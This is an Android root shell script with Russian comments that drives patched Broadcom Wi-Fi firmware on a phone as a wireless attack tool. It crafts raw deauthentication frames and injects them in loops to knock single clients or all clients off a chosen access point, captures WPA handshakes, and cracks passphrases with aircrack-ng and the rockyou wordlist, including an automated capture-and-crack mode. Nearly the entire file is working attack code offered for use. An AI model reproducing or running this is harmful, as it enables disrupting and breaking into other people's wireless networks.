#!/system/bin/sh
# s10ctl — действия для кнопочного пульта (запускать от root)
BIN=/data/local/tmp/wlcmon2
W=/data/local/tmp
fw_nexmon() {
  chmod 666 /sys/module/dhd/parameters/firmware_path 2>/dev/null
  echo -n bcmdhd_sta.bin > /sys/module/dhd/parameters/firmware_path
  /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
  sleep 2
  /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
  sleep 8
  /system/bin/ip link set wlan0 up >/dev/null 2>&1
}
fw_monitor() {
  echo -n bcmdhd_mon.bin > /sys/module/dhd/parameters/firmware_path
  /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
  sleep 2
  /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
  sleep 6
}
deauth_send() {
  B=$(echo "$1" | tr -d ':')
  DA=$(echo "$2" | tr -d ':')
  HX="c0000000${DA}${B}${B}00000700"
  i=0
  while [ "$i" -lt "$3" ]; do $BIN inject "$HX" >/dev/null 2>&1; i=$((i+1)); sleep 0.1; done
}
case "$1" in
  scan)
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 3
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    $BIN scanall
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    ;;
  capture)
    BSSID="$2"; CH="$3"; SECS="${4:-60}"; OUT="${5:-$W/cap.pcap}"
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 3
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    $BIN sdump "$SECS" "$OUT" "$CH" 2>&1 | tail -2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    ls -la "$OUT"
    ;;
  deauth)
    BSSID="$2"; A3="$3"; N=20; CLIENT=""
    case "$A3" in
      [0-9]*) N="$A3" ;;
      ??:*) CLIENT="$A3" ;;
    esac
    [ -n "$4" ] && N="$4"
    B=$(echo "$BSSID" | tr -d ':')
    if [ -n "$CLIENT" ]; then DA=$(echo "$CLIENT" | tr -d ':'); else DA=ffffffffffff; fi
    HX="c0000000${DA}${B}${B}00000700"
    echo "deauth: bssid=$B ssid_hex=$HX n=$N"
    chmod 666 /sys/module/dhd/parameters/firmware_path 2>/dev/null
    echo -n bcmdhd_sta.bin > /sys/module/dhd/parameters/firmware_path
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    sleep 8
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    FW=$(cat /sys/module/dhd/parameters/info_string 2>/dev/null | grep -o '18\.[0-9.]*' | head -1)
    echo "fw=$FW"
    i=0
    while [ "$i" -lt "$N" ]; do $BIN inject "$HX" >/dev/null 2>&1; i=$((i+1)); sleep 0.1; done
    echo "sent $N"
    echo -n bcmdhd_mon.bin > /sys/module/dhd/parameters/firmware_path
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    sleep 6
    echo "restored $(cat /sys/module/dhd/parameters/info_string | grep -o '18\.[0-9.]*' | head -1)"
    ;;
  crack)
    CAP="$2"; BSSID="$3"
    /system/bin/aircrack-ng -w "$W/rockyou.txt" -b "$BSSID" "$CAP" 2>&1 | tr '\r' '\n' | tr -d '\033' | sed 's/\[[0-9;]*[A-Za-z]//g' | grep -aE "KEY FOUND|Passphrase not in|No valid|handshake" | uniq | tail -4
    ;;
  bootcheck2)
    dd if=/dev/block/by-name/boot bs=1 count=8 2>/dev/null | od -An -c
    dd if=/dev/block/by-name/boot bs=1 skip=4096 count=16 2>/dev/null | od -An -tx1
    ;;
  bootcheck)
    dd if=/dev/block/by-name/boot bs=1 skip=12139792 count=4 2>/dev/null | od -An -tx1
    ;;
  dbg)
    dmesg 2>/dev/null | grep -iE 'monitor|802.11|trap' | tail -6
    ;;
  monoff)
    /system/bin/cmd wifi set-wifi-enabled disabled 2>&1 | head -2
    sleep 3
    /system/bin/ip link set wlan0 up 2>&1 | head -2
    $BIN sdump 6 /data/local/tmp/m1.pcap 11
    ls -la /data/local/tmp/m1.pcap
    ;;
  helpwifi)
    /system/bin/cmd wifi help 2>&1 | head -40
    ;;
  sys)
    id; cat /proc/self/status 2>/dev/null | grep -E 'CapEff|CapBnd'; cat /proc/self/attr/current
    ;;
  auto)
    BSSID="$2"; CH="$3"; SECS="${4:-60}"; OUT="${5:-$W/capauto.pcap}"
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 3
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    $BIN sdump "$SECS" "$OUT" 2>&1 | tail -2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    ls -la "$OUT"
    echo "--- crack ---"
    timeout 900 /system/bin/aircrack-ng -w "$W/rockyou.txt" -b "$BSSID" "$OUT" 2>&1 | tr '\r' '\n' | tr -d '\033' | sed 's/\[[0-9;]*[A-Za-z]//g' | grep -aE "KEY FOUND|Passphrase not in|No valid|handshake" | uniq | tail -4
    ;;
  clients)
    BSSID="$2"; CH="$3"; SECS="${4:-20}"
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 3
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    $BIN clients "$BSSID" "$CH" "$SECS" 2>&1
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    ;;
  kickall)
    BSSID="$2"; LIST="$3"; N="${4:-10}"
    echo "kickall bssid=$BSSID n=$N list=$LIST"
    fw_nexmon
    deauth_send "$BSSID" ff:ff:ff:ff:ff:ff "$N"
    OLDIFS=$IFS; IFS=','
    for M in $LIST; do
      if [ -n "$M" ]; then echo "deauth $M"; deauth_send "$BSSID" "$M" "$N"; fi
    done
    IFS=$OLDIFS
    fw_monitor
    echo "done"
    ;;
  kick)
    BSSID="$2"; CLIENT="$3"; N="${4:-10}"
    echo "kick bssid=$BSSID client=$CLIENT n=$N"
    fw_nexmon
    deauth_send "$BSSID" "$CLIENT" "$N"
    fw_monitor
    echo "done"
    ;;
  fwm)
    V="$2"
    echo "arg='$V'"
    chmod 666 /sys/module/dhd/parameters/firmware_path 2>&1
    if [ -n "$V" ]; then echo -n "$V" > /sys/module/dhd/parameters/firmware_path; else echo -n "" > /sys/module/dhd/parameters/firmware_path; fi
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    sleep 8
    echo "path=$(cat /sys/module/dhd/parameters/firmware_path)"
    cat /sys/module/dhd/parameters/info_string 2>/dev/null | tail -2
    ;;
  fw)
    cat /sys/module/dhd/parameters/firmware_path 2>&1; echo; cat /sys/module/dhd/parameters/info_string 2>&1 | tail -2
    ;;
  *)
    echo "usage: s10ctl scan|capture|deauth|crack"
    ;;
esac
